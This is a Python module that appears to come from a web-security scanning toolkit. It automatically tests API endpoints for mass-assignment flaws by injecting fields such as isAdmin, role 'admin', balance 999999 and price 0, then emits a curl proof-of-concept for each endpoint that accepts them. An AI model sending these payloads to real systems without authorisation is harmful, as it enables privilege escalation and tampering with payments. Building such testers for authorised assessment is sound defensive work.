"""Mass assignment auto-tester — OWASP API3:2023 (Broken Object Property-Level Authz).

For each writable endpoint (POST / PUT / PATCH) we found during recon, we
replay the request with a baseline body + the same body augmented with
"authority-granting" extra fields (isAdmin, role, verified, etc.). If
the server accepts the override (same 2xx, or a response that reflects
the elevated attribute back), we flag it.

False-positive guard: we only flag when BOTH
  1. the baseline request also succeeded, AND
  2. the augmented response is semantically different in a way that
     indicates the extra field was processed (reflected value, altered
     role claim, or a privileged field in the returned JSON).

That blocks the common FP where every request returns the same generic
"OK" page regardless of body.
"""
from __future__ import annotations

import json
import logging
import re
from typing import Any, Dict, List, Optional

log = logging.getLogger("mass_assignment")


# High-value fields that typically indicate privilege/state elevation
_PRIVILEGED_PAYLOAD = {
    "isAdmin":     True,
    "is_admin":    True,
    "admin":       True,
    "role":        "admin",
    "roles":       ["admin"],
    "is_superuser": True,
    "is_staff":    True,
    "verified":    True,
    "email_verified": True,
    "is_active":   True,
    "active":      True,
    "status":      "approved",
    "balance":     999999,
    "credits":     999999,
    "price":       0,
    "amount":      0,
    "discount":    100,
    "approved":    True,
    "kyc_verified": True,
}


# Response markers suggesting the privileged attribute stuck
_REFLECTED_MARKERS = [
    r'"role"\s*:\s*"admin"',
    r'"roles"\s*:\s*\[\s*"admin"',
    r'"isAdmin"\s*:\s*true',
    r'"is_admin"\s*:\s*true',
    r'"is_superuser"\s*:\s*true',
    r'"verified"\s*:\s*true',
    r'"approved"\s*:\s*true',
]


def scan_endpoint(http, url: str, method: str = "POST",
                  baseline_body: Optional[Dict] = None) -> List[Dict[str, Any]]:
    """Run the mass-assignment test on a single endpoint.

    `http` is an HttpSession with auth already attached.
    Returns a list of findings (0 or 1 typically).
    """
    findings: List[Dict[str, Any]] = []
    try:
        baseline_body = baseline_body or {}
        # Baseline — did the raw request even work?
        tx_a = http.request(
            method=method, url=url,
            headers={"Content-Type": "application/json"},
            json_body=baseline_body,
        )
    except Exception as exc:
        log.warning("[mass_assignment] baseline failed on %s: %s", url, exc)
        return findings

    if tx_a.status_code >= 400:
        # Endpoint rejects empty body — skip, we can't compare
        return findings

    # Augmented — same body + privileged extras
    augmented = dict(baseline_body)
    augmented.update(_PRIVILEGED_PAYLOAD)
    try:
        tx_b = http.request(
            method=method, url=url,
            headers={"Content-Type": "application/json"},
            json_body=augmented,
        )
    except Exception as exc:
        log.warning("[mass_assignment] augmented failed on %s: %s", url, exc)
        return findings

    if tx_b.status_code >= 400:
        # Server rejected the enriched body — safe, no finding
        return findings

    # Does the response reflect one of the privileged attributes back?
    body = tx_b.response_body or ""
    for pat in _REFLECTED_MARKERS:
        if re.search(pat, body, re.IGNORECASE):
            findings.append({
                "vuln_type": "mass_assignment",
                "severity":  "high",
                "title":     "Mass assignment — privileged field accepted + reflected",
                "url":       url,
                "evidence":  f"method={method}, augmented body accepted + response contains {pat!r}: "
                             f"{body[:300]}",
                "exploited": True,
                "poc_command": (
                    f"curl -X {method} {url!r} "
                    f"-H 'Content-Type: application/json' "
                    f"-d '{json.dumps(augmented)[:300]}'"
                ),
                "mass_assignment_fields": [k for k in _PRIVILEGED_PAYLOAD
                                           if k.lower() in body.lower()],
            })
            break  # one finding per endpoint is enough
    return findings


def scan_endpoints(http, endpoints: List[Dict[str, Any]],
                   max_endpoints: int = 20) -> List[Dict[str, Any]]:
    """Scan a list of endpoint dicts (from api_scanner.discover_api hits
    or ffuf paths). Each entry needs `url` + optional `method`."""
    all_findings: List[Dict[str, Any]] = []
    for ep in endpoints[:max_endpoints]:
        url = ep.get("url") or ep.get("path") or ""
        if not url:
            continue
        method = (ep.get("method") or "POST").upper()
        # Only scan write methods
        if method not in ("POST", "PUT", "PATCH"):
            continue
        all_findings.extend(scan_endpoint(http, url, method=method))
    return all_findings
